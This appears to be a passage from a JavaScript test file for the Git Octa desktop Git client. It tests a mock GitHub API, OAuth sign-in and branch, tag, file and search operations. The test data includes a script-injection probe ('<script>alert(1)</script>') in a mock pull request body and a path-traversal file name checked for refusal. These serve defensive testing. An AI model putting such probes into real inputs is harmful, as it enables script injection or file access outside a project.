        // Connect to GitHub: the browser flow's code exchange (with PKCE) and the device flow.
        const b = raw ? JSON.parse(raw) : {};
        if (req.url === '/login/oauth/access_token' && b.code) {
          const pkce =
            crypto
              .createHash('sha256')
              .update(b.code_verifier ?? '')
              .digest('base64url') === oauthChallenge;
          return json(
            200,
            b.client_id === 'octa-client' &&
              b.client_secret === 'octa-secret' &&
              b.code === 'octa-code' &&
              pkce &&
              b.redirect_uri?.startsWith('http://127.0.0.1:')
              ? { access_token: 'gho_browser' }
              : { error: 'bad_verification_code' },
          );
        }
        if (req.url === '/login/device/code')
          return json(200, {
            device_code: 'dc',
            user_code: 'ABCD-EFGH',
            verification_uri: 'https://github.com/login/device',
            expires_in: 900,
            interval: 0.05,
          });
        if (req.url === '/login/oauth/access_token' && b.device_code === 'dc') {
          return json(
            200,
            writes.filter((w) => w.body?.device_code).length < 2
              ? { error: 'authorization_pending' }
              : { access_token: 'gho_device' },
          );
        }
        return json(404, { message: 'Not Found' });
      }
      if (req.url === '/repos/ada/demo/pulls/2') {
        return json(200, {
          ...pr(2, 'bob'),
          body: 'Fixes **it**',
          body_html: '<p>Fixes <strong>it</strong></p><script>alert(1)</script>',
          state: 'open',
          merged: false,
          mergeable: true,
          mergeable_state: 'clean',
          commits: 2,
          additions: 3,
          deletions: 1,
          changed_files: 2,
          base: { ref: 'main', sha: 'c'.repeat(40), repo: { full_name: 'ada/demo' } },
        });
      }
      if (req.url.startsWith('/repos/ada/demo/pulls/2/reviews'))
        return json(200, [
          { id: 1, user: { login: 'carol' }, state: 'APPROVED', body: '', submitted_at: '2026-01-01T00:00:00Z' },
        ]);
      if (req.url.startsWith('/repos/ada/demo/issues/2/comments'))
        return json(200, [
          { id: 2, user: { login: 'bob' }, body: 'hi', body_html: '<p>hi</p>', created_at: '2026-01-01T01:00:00Z' },
        ]);
      if (req.url.startsWith('/repos/ada/demo/pulls/2/files'))
        return json(200, [
          { filename: 'a.txt', status: 'modified', additions: 1, deletions: 0 },
          { filename: 'b.txt', previous_filename: 'c.txt', status: 'renamed', additions: 0, deletions: 0 },
        ]);
      if (req.url.startsWith(`/repos/ada/demo/commits/${'a'.repeat(40)}/check-runs`))
        return json(200, {
          check_runs: [
            { name: 'ci', status: 'completed', conclusion: 'success', html_url: 'https://ci' },
            { name: 'e2e', status: 'in_progress' },
          ],
        });
      if (req.url === `/repos/ada/demo/commits/${'a'.repeat(40)}/status`)
        return json(200, { statuses: [{ context: 'lint', state: 'error' }] });
      if (req.url === '/user') return json(200, { login: 'ada' });
      if (req.url === '/repos/ada/demo/pulls?state=open&per_page=100') {
        return json(
          200,
          [
            pr(1, 'ada'),
            pr(2, 'bob', { requested_reviewers: [{ login: 'ada' }], labels: [{ name: 'bug' }], draft: true }),
          ],
          { link: `<http://${req.headers.host}/repos/ada/demo/pulls?state=open&per_page=100&page=2>; rel="next"` },
        );
      }
      if (req.url === '/repos/ada/demo/pulls?state=open&per_page=100&page=2') {
        return json(200, [
          pr(3, 'bob', {
            assignees: [{ login: 'ada' }],
            head: {
              ref: 'fix',
              sha: 'b'.repeat(40),
              repo: { full_name: 'bob/demo', owner: { login: 'bob' }, clone_url: 'https://github.com/bob/demo.git' },
            },
          }),
        ]);
      }
      if (req.url === '/repos/ada/demo/issues?state=open&per_page=100') {
        return json(200, [
          {
            number: 4,
            title: 'Login fails',
            html_url: 'https://github.com/ada/demo/issues/4',
            user: { login: 'bob' },
            assignees: [{ login: 'ada' }],
            labels: [{ name: 'bug' }],
            comments: 2,
          },
          {
            number: 5,
            title: 'Docs',
            html_url: 'https://github.com/ada/demo/issues/5',
            user: { login: 'bob' },
            assignees: [],
            labels: [],
          },
          { number: 1, title: 'PR 1', pull_request: {}, user: { login: 'ada' } },
        ]);
      }
      json(404, { message: 'Not Found' });
    });
    await new Promise((r) => server.listen(0, '127.0.0.1', r));
    process.env.GITOCTA_GITHUB_API = `http://127.0.0.1:${server.address().port}`;
    process.env.GITOCTA_GITHUB_WEB = process.env.GITOCTA_GITHUB_API;
    process.env.GH_TOKEN = 'test-token';
    delete process.env.GITHUB_TOKEN;
    const hosting = require(APP + '/electron/hosting.js');
    // Signing in is the GitHub provider's own (it takes where to save the token).
    const github = require(APP + '/electron/hosting/github.js');
    const { slugOf } = github;
    try {
      const gh = path.join(tmp, 'gh');
      await init(gh);
      for (const [n, u] of [
        ['origin', 'https://github.com/ada/demo.git'],
        ['mirror', 'git@github.com:ada/demo.git'],
        ['private', 'https://github.com/ada/private'],
        ['lab', 'https://git.example.com/ada/demo.git'],
      ]) {
        await ops.addRemote(gh, n, u);
      }
      const list = await hosting.list(gh);
      assert.equal(list.user, 'ada');
      assert.equal(list.connected, true);
      assert.deepEqual(
        list.remotes.map((r) => [r.remote, r.slug]),
        [
          ['origin', 'ada/demo'],
          ['private', 'ada/private'],
        ],
      );
      const [origin, priv] = list.remotes;
      assert.deepEqual(
        origin.pulls.map((p) => p.number),
        [1, 2, 3],
      );
      assert.deepEqual(
        origin.issues.map((i) => i.number),
        [4, 5],
      );
      assert.match(priv.error, /not found/i);
      assert.deepEqual(origin.pulls[2].head, {
        ref: 'fix',
        sha: 'b'.repeat(40),
        repo: 'bob/demo',
        owner: 'bob',
        cloneUrl: 'https://github.com/bob/demo.git',
      });
      assert.ok(seen.every((s) => s.startsWith('Bearer test-token ')));

      // The defaults use @me: the signed-in account on the remote's host.
      const byFilter = (filters, items, kind) =>
        Object.fromEntries(
          filters.map((f) => [f.name, items.filter((it) => matches(it, f.query, kind, 'ada')).map((it) => it.number)]),
        );
      assert.deepEqual(byFilter(defaultPullRequestFilters(true), origin.pulls, 'pr'), {
        'My Pull Requests': [1],
        'Assigned To Me': [3],
        'Review Requested': [2],
        'All Pull Requests': [1, 2, 3],
      });
      assert.deepEqual(byFilter(defaultIssueFilters(true), origin.issues, 'issue'), {
        'All Open Issues': [4, 5],
        'My Open Issues': [4],
      });
      assert.deepEqual(
        defaultPullRequestFilters(false).map((f) => f.name),
        ['All Pull Requests'],
      );
      assert.deepEqual(
        origin.pulls.filter((p) => matches(p, '-label:bug author:ada,bob', 'pr')).map((p) => p.number),
        [1, 3],
      );
      assert.deepEqual(
        origin.pulls.filter((p) => matches(p, 'draft:true "PR 2"', 'pr')).map((p) => p.number),
        [2],
      );
      assert.match(parseQuery('nope:1', 'pr')[1].message, /Invalid property name nope/);
      assert.equal(slugOf('git@github.com:ada/demo.git'), 'ada/demo');
      assert.equal(slugOf('https://gitlab.com/ada/demo.git'), null);
      assert.equal(issueBranchName({ number: 12, title: 'Fix: the Login bug!' }), '12-fix-the-login-bug');

      // The right panel's pull request view, and what it can do.
      const detail = await hosting.call(gh, 'pullRequest', 'origin', 2);
      assert.equal(detail.state, 'open');
      assert.equal(detail.html, '<p>Fixes <strong>it</strong></p><script>alert(1)</script>'); // sanitized in the page
      assert.deepEqual(detail.stats, { commits: 2, additions: 3, deletions: 1, files: 2 });
      assert.equal(detail.base.sha, 'c'.repeat(40));
      assert.deepEqual(
        detail.reviews.map((r) => [r.user.login, r.state]),
        [['carol', 'APPROVED']],
      );
      assert.deepEqual(
        detail.comments.map((c) => [c.user.login, c.html]),
        [['bob', '<p>hi</p>']],
      );
      assert.deepEqual(detail.files, [
        { path: 'a.txt', orig: null, status: 'modified', additions: 1, deletions: 0 },
        { path: 'b.txt', orig: 'c.txt', status: 'renamed', additions: 0, deletions: 0 },
      ]);
      assert.deepEqual(
        detail.checks.map((c) => [c.name, c.state]),
        [
          ['ci', 'success'],
          ['e2e', 'pending'],
          ['lint', 'failure'],
        ],
      );
      assert.equal((await hosting.call(gh, 'comment', 'origin', 2, 'Looks good')).body, 'Looks good');
      await hosting.call(gh, 'merge', 'origin', 2, {
        method: 'squash',
        title: 'Fix crash (#2)',
        message: '',
        sha: 'a'.repeat(40),
      });
      assert.deepEqual(
        writes.find((w) => w.url.endsWith('/merge')),
        {
          method: 'PUT',
          url: '/repos/ada/demo/pulls/2/merge',
          body: { merge_method: 'squash', sha: 'a'.repeat(40), commit_title: 'Fix crash (#2)', commit_message: '' },
        },
      );
      const created = await hosting.call(gh, 'createPullRequest', 'origin', {
        head: 'bob:fix',
        base: 'main',
        title: 'Fix',
        body: 'b',
        draft: true,
        reviewers: ['ada'],
        labels: ['bug'],
      });
      assert.deepEqual([created.number, created.url], [9, 'https://github.com/ada/demo/pull/9']);
      assert.match(created.warnings[0], /^Reviewers: Validation Failed: Review cannot be requested/);
      assert.deepEqual(writes.find((w) => w.url === '/repos/ada/demo/pulls').body, {
        head: 'bob:fix',
        base: 'main',
        title: 'Fix',
        body: 'b',
        draft: true,
      });
      assert.deepEqual(writes.find((w) => w.url === '/repos/ada/demo/issues/9').body, {
        assignees: [],
        labels: ['bug'],
      });
      await assert.rejects(
        () => hosting.call(gh, 'pullRequest', 'lab', 1),
        /not one of this repository's hosted remotes/,
      );
      await assert.rejects(() => hosting.call(gh, 'nope', 'origin'), /Unknown GitHub action/);
      await assert.rejects(() => hosting.call(gh, 'merge', 'origin', 2, { method: 'octopus' }), /Unknown merge method/);
      fs.mkdirSync(path.join(gh, '.github', 'PULL_REQUEST_TEMPLATE'), { recursive: true });
      write(gh, '.github/pull_request_template.md', '## What\n');
      write(gh, '.github/PULL_REQUEST_TEMPLATE/bug.md', '## Bug\n');
      assert.deepEqual(
        hosting.templates(gh).map((t) => t.name),
        ['.github/pull_request_template.md', '.github/PULL_REQUEST_TEMPLATE/bug.md'],
      );

      // Connect to GitHub: authorize in the browser, which
      // GitHub sends back to Git Octa (a one-off 127.0.0.1 server, PKCE).
      process.env.GITOCTA_GITHUB_CLIENT_ID = 'octa-client';
      process.env.GITOCTA_GITHUB_CLIENT_SECRET = 'octa-secret';
      let saved = null;
      const save = (t) => {
        saved = t;
      };
      let start = await github.connectStart();
      assert.equal(start.mode, 'browser');
      let auth = new URL(start.uri);
      assert.equal(auth.pathname, '/login/oauth/authorize');
      assert.equal(auth.searchParams.get('client_id'), 'octa-client');
      assert.equal(auth.searchParams.get('code_challenge_method'), 'S256');
      assert.ok(auth.searchParams.get('scope').split(' ').includes('repo'));
      oauthChallenge = auth.searchParams.get('code_challenge');
      const back = new URL(auth.searchParams.get('redirect_uri'));
      assert.equal(back.hostname, '127.0.0.1');
      assert.equal(
        (await fetch(`${back}?code=octa-code&state=forged`)).status,
        400,
        'a callback with another state is refused',
      );
      const page = await fetch(`${back}?code=octa-code&state=${auth.searchParams.get('state')}`);
      assert.ok((await page.text()).includes('Git Octa is connected to GitHub'));
      await github.connectWait(save);
      assert.equal(saved, 'gho_browser');
      await assert.rejects(() => fetch(String(back)), 'the callback server closes afterwards');

      // Denied in the browser, and cancelled while waiting.
      start = await github.connectStart();
      auth = new URL(start.uri);
      const denied = assert.rejects(github.connectWait(save), /denied/);
      await fetch(
        `${auth.searchParams.get('redirect_uri')}?error=access_denied&state=${auth.searchParams.get('state')}`,
      );
      await denied;
      start = await github.connectStart();
      const cancelled = github.connectWait(save);
      github.connectCancel();
      assert.equal(await cancelled, null);
      await assert.rejects(
        () => fetch(new URL(start.uri).searchParams.get('redirect_uri')),
        'cancel closes the callback server',
      );

      // Without a client secret: GitHub's device flow (a code to enter on GitHub).
      process.env.GITOCTA_GITHUB_CLIENT_SECRET = '';
      start = await github.connectStart();
      assert.deepEqual([start.mode, start.userCode], ['device', 'ABCD-EFGH']);
      await github.connectWait(save);
      assert.equal(saved, 'gho_device');
      process.env.GITOCTA_GITHUB_CLIENT_ID = '';
      await assert.rejects(() => github.connectStart(), /not set up/);
    } finally {
      server.close();
      delete process.env.GH_TOKEN;
      delete process.env.GITOCTA_GITHUB_CLIENT_ID;
      delete process.env.GITOCTA_GITHUB_CLIENT_SECRET;
    }
  }
});

test('drag and drop: fast-forward a branch that is not checked out (non-fast-forwards refused), rebase or list commits of another branch, push to a differently named remote branch; merge into another branch (stash, merge commit, back; conflict stops there, cancel restores); rebase only the selected commits, also interactively', async () => {
  // drag and drop: act on a branch that isn't checked out
  {
    const d = path.join(tmp, 'dnd');
    const g = (...a) => require('node:child_process').execFileSync('git', a, { cwd: d, encoding: 'utf8' }).trim();
    fs.mkdirSync(d);
    g('init', '-b', 'main');
    write(d, 'a.txt', 'a\n');
    g('add', '.');
    g('commit', '-m', 'base');
    g('switch', '-c', 'feature');
    write(d, 'f.txt', 'f\n');
    g('add', '.');
    g('commit', '-m', 'feature work');
    g('switch', 'main');
    g('branch', 'behind', 'main~0');
    write(d, 'm.txt', 'm\n');
    g('add', '.');
    g('commit', '-m', 'main work');
    // fast-forward a branch that isn't checked out; refuse a non-fast-forward
    await ops.fastForwardBranch(d, 'behind', 'main');
    assert.equal(g('rev-parse', 'behind'), g('rev-parse', 'main'));
    await assert.rejects(ops.fastForwardBranch(d, 'feature', 'main'), /Cannot fast-forward feature to main/);
    // the commits an interactive rebase of another branch would replay
    assert.deepEqual(
      (await ops.rebaseCommits(d, g('rev-parse', 'main'), 'feature')).map((c) => c.subject),
      ['feature work'],
    );
    // rebase another branch onto the checked-out one: git checks it out
    await ops.rebase(d, 'main', 'feature');
    assert.equal(g('branch', '--show-current'), 'feature');
    assert.equal(g('rev-parse', 'feature~1'), g('rev-parse', 'main'));
    // push a branch to a remote branch with another name
    const bare2 = path.join(tmp, 'dnd.git');
    require('node:child_process').execFileSync('git', ['init', '--bare', '-b', 'main', bare2]);
    g('remote', 'add', 'origin', bare2);
    await ops.pushTo(d, 'origin', 'feature', 'review/feature');
    assert.equal(
      require('node:child_process')
        .execFileSync('git', ['rev-parse', 'review/feature'], { cwd: bare2, encoding: 'utf8' })
        .trim(),
      g('rev-parse', 'feature'),
    );
    assert.equal(g('rev-parse', '--abbrev-ref', 'feature@{upstream}'), 'origin/review/feature');

    // Merge into a branch that isn't checked out: local changes
    // stashed, a merge commit there (even when it could fast-forward), and
    // back to the original branch with the changes restored.
    g('switch', '-q', 'main');
    g('branch', 'into', 'main~1');
    write(d, 'dirty.txt', 'local\n');
    write(d, 'a.txt', 'a edited\n');
    await ops.mergeInto(d, 'main', 'into');
    assert.equal(g('branch', '--show-current'), 'main');
    assert.equal(
      g('rev-list', '--parents', '-n', '1', 'into').split(' ').length,
      3,
      'a merge commit, not a fast-forward',
    );
    assert.equal(fs.readFileSync(path.join(d, 'dirty.txt'), 'utf8'), 'local\n');
    assert.equal(fs.readFileSync(path.join(d, 'a.txt'), 'utf8'), 'a edited\n');
    assert.equal(g('stash', 'list'), '');
    g('checkout', '--', 'a.txt');
    // A conflict stops on the target; cancelling aborts, comes back and restores.
    g('switch', '-q', '-c', 'c1', 'main');
    write(d, 'a.txt', 'one\n');
    g('commit', '-qam', 'c1');
    g('switch', '-q', '-c', 'c2', 'main');
    write(d, 'a.txt', 'two\n');
    g('commit', '-qam', 'c2');
    g('switch', '-q', 'main');
    let r = await ops.mergeInto(d, 'c1', 'c2');
    assert.ok(r.conflict);
    assert.equal(g('branch', '--show-current'), 'c2');
    assert.match(g('stash', 'list'), /Auto stash before merge of "c1" and "c2"/);
    await ops.mergeIntoAbort(d, r.back, r.stash);
    assert.equal(g('branch', '--show-current'), 'main');
    assert.equal(fs.readFileSync(path.join(d, 'dirty.txt'), 'utf8'), 'local\n');
    assert.equal(g('stash', 'list'), '');
    assert.equal(g('rev-parse', 'c2~1'), g('rev-parse', 'main'), 'c2 left as it was');
    // The plain merge makes a merge commit too.
    g('branch', 'ahead', 'main');
    g('switch', '-q', 'ahead');
    write(d, 'h.txt', 'h\n');
    g('add', 'h.txt');
    g('commit', '-qm', 'ahead');
    g('switch', '-q', 'main');
    await ops.merge(d, 'ahead', false, true);
    assert.equal(g('rev-list', '--parents', '-n', '1', 'HEAD').split(' ').length, 3);

    // "Rebase onto X > N selected commits": only the newest commits move.
    g('switch', '-q', '-c', 'sel', 'main');
    for (const n of ['s1', 's2']) {
      write(d, `${n}.txt`, n);
      g('add', `${n}.txt`);
      g('commit', '-qm', n);
    }
    await ops.rebase(d, 'c1', undefined, g('rev-parse', 'sel~2'));
    assert.equal(g('rev-parse', 'sel~2'), g('rev-parse', 'c1'));
    assert.equal(g('log', '--format=%s', '-2', 'sel'), 's2\ns1');
    // ...and interactively, with the steps applied.
    g('switch', '-q', '-c', 'sel2', 'main');
    for (const n of ['t1', 't2']) {
      write(d, `${n}.txt`, n);
      g('add', `${n}.txt`);
      g('commit', '-qm', n);
    }
    const base = g('rev-parse', 'sel2~2');
    const steps = (await ops.rebaseCommits(d, base)).map((c) => ({
      sha: c.sha,
      action: c.subject === 't1' ? 'drop' : 'pick',
    }));
    await ops.rebaseInteractive(d, base, steps, undefined, g('rev-parse', 'c2'));
    assert.equal(g('rev-parse', 'sel2~1'), g('rev-parse', 'c2'));
    assert.equal(g('log', '--format=%s', '-1', 'sel2'), 't2');
  }
});

test('tags (create, annotate, push, delete from remote), push URLs, File View text, editing with CRLF kept, create/delete files, ignore whitespace, folder patches, whole-history commit search (messages, changes, paths), add a submodule', async () => {
  {
    // Everyday basics: tags, remotes, files, folders, search.
    const d = path.join(tmp, 'basics');
    const origin = path.join(tmp, 'basics-origin.git');
    const g = (...args) =>
      require('node:child_process')
        .execFileSync('git', ['-C', d, ...args], { encoding: 'utf8' })
        .trim();
    require('node:child_process').execFileSync('git', ['init', '-q', '--bare', '-b', 'main', origin]);
    await init(d);
    write(d, 'a.txt', 'one\n  two\nthree\n');
    await ops.stageAll(d);
    await ops.commit(d, 'First\n\nThe body mentions a needle', false);
    write(d, 'b.txt', 'b\n');
    await ops.stageAll(d);
    await ops.commit(d, 'Second', false);
    const [second, first] = (await ops.log(d)).map((c) => c.sha);
    g('remote', 'add', 'origin', origin);

    // Tags: lightweight, then annotated in place; pushed and deleted remotely.
    await ops.createTag(d, 'light', first, '', undefined);
    let tags = (await ops.refs(d)).tags;
    assert.deepEqual(
      tags.map((t) => [t.name, t.sha, t.annotated]),
      [['light', first, false]],
    );
    await ops.annotateTag(d, 'light', 'Now annotated', false);
    tags = (await ops.refs(d)).tags;
    assert.deepEqual(
      tags.map((t) => [t.sha, t.annotated]),
      [[first, true]],
    );
    assert.equal(g('cat-file', '-t', 'refs/tags/light'), 'tag');
    await assert.rejects(() => ops.annotateTag(d, 'light', '  '), /needs a message/);
    await ops.pushTag(d, 'origin', 'light');
    assert.match(g('ls-remote', '--tags', 'origin'), /refs\/tags\/light/);
    await ops.deleteRemoteTag(d, 'origin', 'light');
    assert.doesNotMatch(g('ls-remote', '--tags', 'origin'), /refs\/tags\/light/);

    // A remote branch already deleted on the server (say after its pull request
    // merged): deleting it succeeds and drops the stale remote-tracking ref.
    g('push', '-q', 'origin', 'HEAD:refs/heads/gone');
    g('fetch', '-q', 'origin');
    g('--git-dir', origin, 'branch', '-D', 'gone');
    await ops.deleteRemoteBranch(d, 'origin', 'gone');
    assert.doesNotMatch(g('for-each-ref', 'refs/remotes/origin'), /origin\/gone/);

    // A separate push URL, and back.
    await ops.setRemotePushUrl(d, 'origin', '/elsewhere.git');
    assert.deepEqual((await ops.remotes(d))[0], { name: 'origin', url: origin, pushUrl: '/elsewhere.git' });
    await ops.setRemotePushUrl(d, 'origin', '');
    assert.equal((await ops.remotes(d))[0].pushUrl, undefined);

    // File View text, editing (CRLF kept), creating and deleting files.
    assert.equal((await ops.fileText(d, first, 'a.txt')).text, 'one\n  two\nthree\n');
    assert.equal(await ops.fileText(d, first, 'b.txt'), null);
    write(d, 'bin.dat', Buffer.from([1, 0, 2]));
    assert.equal((await ops.fileText(d, 'worktree', 'bin.dat')).binary, true);
    write(d, 'crlf.txt', 'x\r\ny\r\n');
    await ops.saveFile(d, 'crlf.txt', 'x\nchanged\n');
    assert.equal(fs.readFileSync(path.join(d, 'crlf.txt'), 'utf8'), 'x\r\nchanged\r\n');
    await ops.createFile(d, 'new/dir/file.md');
    assert.equal(fs.readFileSync(path.join(d, 'new/dir/file.md'), 'utf8'), '');
    await assert.rejects(() => ops.createFile(d, 'new/dir/file.md'), /already exists/);
    await assert.rejects(() => ops.createFile(d, '../escape.txt'), /outside/);
    await ops.deleteFile(d, 'new/dir/file.md');
    assert.equal(fs.existsSync(path.join(d, 'new/dir/file.md')), false);
    await assert.rejects(() => ops.deleteFile(d, 'new'), /is a folder/);

    // Whitespace-only changes can be left out of a diff.
    write(d, 'a.txt', 'one\n    two\nthree  \n');
    assert.match(await ops.fileDiff(d, 'a.txt', 'unstaged'), /^\+ {4}two$/m);
    assert.equal((await ops.fileDiff(d, 'a.txt', 'unstaged', 3, true)).trim(), '');
    g('checkout', '--', 'a.txt');

    // A folder's changes as one patch, new files included.
    fs.mkdirSync(path.join(d, 'pkg'));
    write(d, 'pkg/x.txt', 'x\n');
    write(d, 'b.txt', 'b2\n');
    const patch = await ops.wipPatch(d, ['pkg/x.txt', 'b.txt'], false);
    assert.match(patch, /\+\+\+ b\/pkg\/x\.txt/);
    assert.match(patch, /\+b2/);
    g('checkout', '--', 'b.txt');
    fs.rmSync(path.join(d, 'pkg'), { recursive: true });
    fs.rmSync(path.join(d, 'bin.dat'));
    fs.rmSync(path.join(d, 'crlf.txt'));

    // Commit search over the whole history: bodies, authors, sha prefixes.
    assert.deepEqual(await ops.searchCommits(d, 'NEEDLE'), [{ sha: first, index: 1 }]);
    assert.deepEqual(
      (await ops.searchCommits(d, 'test user')).map((c) => c.sha),
      [second, first],
    );
    assert.deepEqual(await ops.searchCommits(d, second.slice(0, 8)), [{ sha: second, index: 0 }]);
    assert.deepEqual(await ops.searchCommits(d, 'no such text'), []);
    // By change: an added or removed line has the text, matched as typed.
    assert.deepEqual(await ops.searchCommits(d, 'TWO', {}, 'change'), [{ sha: first, index: 1 }]);
    assert.deepEqual(await ops.searchCommits(d, 'needle', {}, 'change'), []);
    assert.deepEqual(await ops.searchCommits(d, 'o.*e', {}, 'change'), []);
    // By path: a changed file's path has the text.
    assert.deepEqual(await ops.searchCommits(d, 'B.TXT', {}, 'path'), [{ sha: second, index: 0 }]);
    assert.deepEqual(await ops.searchCommits(d, '*', {}, 'path'), []);
    await assert.rejects(ops.searchCommits(d, 'x', {}, 'everything'), /Unknown search/);

    // A submodule from a local repository.
    Object.assign(process.env, {
      GIT_CONFIG_COUNT: '1',
      GIT_CONFIG_KEY_0: 'protocol.file.allow',
      GIT_CONFIG_VALUE_0: 'always',
    });
    try {
      g('push', '-q', 'origin', 'HEAD:refs/heads/main');
      await ops.submoduleAdd(d, origin, 'libs/sub');
    } finally {
      for (const k of ['GIT_CONFIG_COUNT', 'GIT_CONFIG_KEY_0', 'GIT_CONFIG_VALUE_0']) delete process.env[k];
    }
    assert.deepEqual(
      (await ops.submodules(d)).map((m) => m.path),
      ['libs/sub'],
    );
    assert.match(fs.readFileSync(path.join(d, '.gitmodules'), 'utf8'), /path = libs\/sub/);
  }
});

test('pinning a branch to the left puts its first-parent line in the first column', async () => {
  {
    // "Pin to Left": the pinned branch's line keeps column 0.
    const c = (sha, ...parents) => ({ sha, parents, time: 0 });
    const log = [c('m2', 'm1'), c('f2', 'f1'), c('f1', 'm1'), c('m1', 'm0'), c('m0')];
    const plain = layoutGraph(log).rows.map((r) => r.col);
    assert.equal(plain[1], 1);
    const pinned = layoutGraph(log, pinnedChain(log, 'f2')).rows.map((r) => r.col);
    assert.deepEqual([pinned[1], pinned[2], pinned[3], pinned[4]], [0, 0, 0, 0]);
    assert.notEqual(pinned[0], 0);
  }
});

test('revert one hunk of a commit in the working copy: modified, renamed, added and deleted files', async () => {
  {
    // "Revert This Hunk": a commit's hunk applied in reverse to the working copy.
    const r = path.join(tmp, 'revert');
    await init(r);
    const g = (...a) => require('node:child_process').execFileSync('git', a, { cwd: r, encoding: 'utf8' });
    const lines = (n, edit = {}) =>
      Array.from({ length: n }, (_, i) => edit[i + 1] ?? `line ${i + 1}`).join('\n') + '\n';
    write(r, 'two hunks.txt', lines(30));
    write(r, 'old-name.txt', lines(5));
    write(r, 'gone.txt', 'keep me\n');
    g('add', '-A');
    g('commit', '-qm', 'base');
    write(r, 'two hunks.txt', lines(30, { 2: 'line 2 changed', 28: 'line 28 changed' }));
    g('mv', 'old-name.txt', 'new-name.txt');
    write(r, 'new-name.txt', lines(5, { 3: 'line 3 changed' }));
    write(r, 'added.txt', 'new file\n');
    g('rm', '-q', 'gone.txt');
    g('add', '-A');
    g('commit', '-qm', 'change');
    const sha = g('rev-parse', 'HEAD').trim();
    const revert = async (file, status, hunk = 0, orig) => {
      const [f] = parseDiff(await ops.commitFileDiff(r, sha, file, orig));
      await ops.applyPatch(r, revertPatch(f, f.hunks[hunk], status, file), { cached: false, reverse: true });
    };
    await revert('two hunks.txt', 'M', 1);
    assert.equal(fs.readFileSync(path.join(r, 'two hunks.txt'), 'utf8'), lines(30, { 2: 'line 2 changed' }));
    await revert('new-name.txt', 'R', 0, 'old-name.txt');
    assert.equal(fs.readFileSync(path.join(r, 'new-name.txt'), 'utf8'), lines(5));
    assert.ok(!fs.existsSync(path.join(r, 'old-name.txt')), 'the rename is not undone');
    await revert('added.txt', 'A');
    assert.equal(fs.readFileSync(path.join(r, 'added.txt'), 'utf8'), '');
    await revert('gone.txt', 'D');
    assert.equal(fs.readFileSync(path.join(r, 'gone.txt'), 'utf8'), 'keep me\n');
    assert.match(
      revertPatch({ header: [] }, { header: '@@ -1 +1 @@', lines: [] }, 'M', 'a"b.txt'),
      /^diff --git "a\/a\\"b.txt" "b\/a\\"b.txt"$/m,
    );
  }
});

test('syntax highlighting: languages by file name, lines split with open spans, word marks, each diff side apart, long lines skipped', async () => {
  {
    // Syntax highlighting: one HTML string per line, spans re-opened across
    // lines, changed-word marks kept outside highlight.js's tags.
    assert.equal(langFor('src/App.jsx'), 'javascript');
    assert.equal(langFor('Dockerfile'), 'dockerfile');
    assert.equal(langFor('notes.unknownext'), null);
    const html = highlightLines(['const a = 1; /* one', 'two */ let b = "<x>";'], 'javascript');
    assert.equal(html.length, 2);
    assert.match(html[0], /^<span class="hljs-keyword">const<\/span>/);
    assert.match(html[1], /^<span class="hljs-comment">two \*\/<\/span>/);
    assert.ok(html[1].includes('&quot;&lt;x&gt;&quot;'), 'text is escaped');
    assert.equal(
      markHtml('<span class="k">let</span> ab', [2, 5]),
      '<span class="k">le<span class="word">t</span></span><span class="word"> a</span>b',
    );
    const hunk = highlightHunk(
      [
        { t: 'ctx', text: '/* c' },
        { t: 'del', text: 'old */' },
        { t: 'add', text: 'x */' },
      ],
      'javascript',
    );
    assert.ok(
      hunk.every((l) => l.html.includes('hljs-comment')),
      'each side coloured as its own text',
    );
    assert.equal(highlightLines(['a'.repeat(5000)], 'javascript'), null);
  }
});

test('Changes column stats (merges, binary files, unknown shas) and the labels each graph row belongs to', async () => {
  {
    // The Changes column: files and lines per commit, a merge against its
    // first parent, binary files with no lines, unknown shas left out.
    const r = path.join(tmp, 'stats');
    await init(r);
    const g = (...a) => require('node:child_process').execFileSync('git', a, { cwd: r, encoding: 'utf8' }).trim();
    write(r, 'a.txt', 'one\ntwo\nthree\n');
    g('add', '-A');
    g('commit', '-qm', 'root');
    const root = g('rev-parse', 'HEAD');
    const base = g('symbolic-ref', '--short', 'HEAD');
    write(r, 'a.txt', 'one\nTWO\nthree\nfour\n');
    fs.writeFileSync(path.join(r, 'pic.bin'), Buffer.from([0, 1, 2, 0, 255]));
    g('add', '-A');
    g('commit', '-qm', 'edit');
    const edit = g('rev-parse', 'HEAD');
    g('switch', '-qc', 'side', root);
    write(r, 'b.txt', 'b\n');
    g('add', '-A');
    g('commit', '-qm', 'side');
    g('switch', '-q', base);
    g('merge', '-q', '--no-edit', 'side');
    const merge = g('rev-parse', 'HEAD');
    const stats = await ops.commitStats(r, [root, edit, merge, 'f'.repeat(40), '--all']);
    assert.deepEqual(stats[root], { files: 1, additions: 3, deletions: 0 });
    assert.deepEqual(stats[edit], { files: 2, additions: 2, deletions: 1 });
    assert.deepEqual(stats[merge], { files: 1, additions: 1, deletions: 0 });
    assert.equal(Object.keys(stats).length, 3);
    assert.deepEqual(await ops.commitStats(r, []), {});

    // Which labels each row belongs to: a branch's first-parent line, until
    // a row another branch already reached; tags don't pass down.
    const c = (sha, parents) => ({ sha, parents });
    const commits = [c('m', ['h', 's']), c('s', ['b']), c('h', ['t']), c('t', ['b']), c('b', [])];
    const L = (name, extra) => ({ key: name, name, remotes: [], ...extra });
    const main = L('main', { local: { name: 'main' }, remotes: [{ name: 'origin/main' }] });
    const side = L('side', { local: { name: 'side' } });
    const tag = L('v1', { tag: { name: 'v1' } });
    const owners = refOwners(
      commits,
      new Map([
        ['m', [main]],
        ['s', [side]],
        ['t', [tag]],
      ]),
    );
    assert.equal(owners.get('h').inherited, owners.get('m').own);
    assert.equal(owners.get('t').inherited[0].name, 'main', 'a tagged row keeps its branch');
    assert.equal(
      owners.get('b').inherited[0].name,
      'side',
      'between two children it is the first parent of, the newer wins',
    );
    const ids = labelIds(main);
    assert.deepEqual(ids, ['h:main', 'r:origin/main']);
    assert.ok(['m', 'h', 't'].every((sha) => ownedBy(owners.get(sha), ids, false)));
    assert.ok(!ownedBy(owners.get('s'), ids, false) && !ownedBy(owners.get('b'), ids, false));
    // A commit prefers the child it is the first parent of, however new the other.
    const fp = refOwners(
      [c('A', ['q', 'p']), c('B', ['p']), c('q', ['p']), c('p', [])],
      new Map([
        ['A', [L('feat')]],
        ['B', [L('main2')]],
      ]),
    );
    assert.equal(fp.get('p').inherited[0].name, 'main2');
    assert.equal(fp.get('q').inherited[0].name, 'feat');
    assert.ok(
      ownedBy(owners.get('t'), labelIds(tag), true) && !ownedBy(owners.get('h'), labelIds(tag), true),
      'a tag highlights its own row',
    );
    assert.ok(ownedBy(owners.get('m'), ['r:origin/main'], false), 'a remote branch matches the label it shares');
  }
});

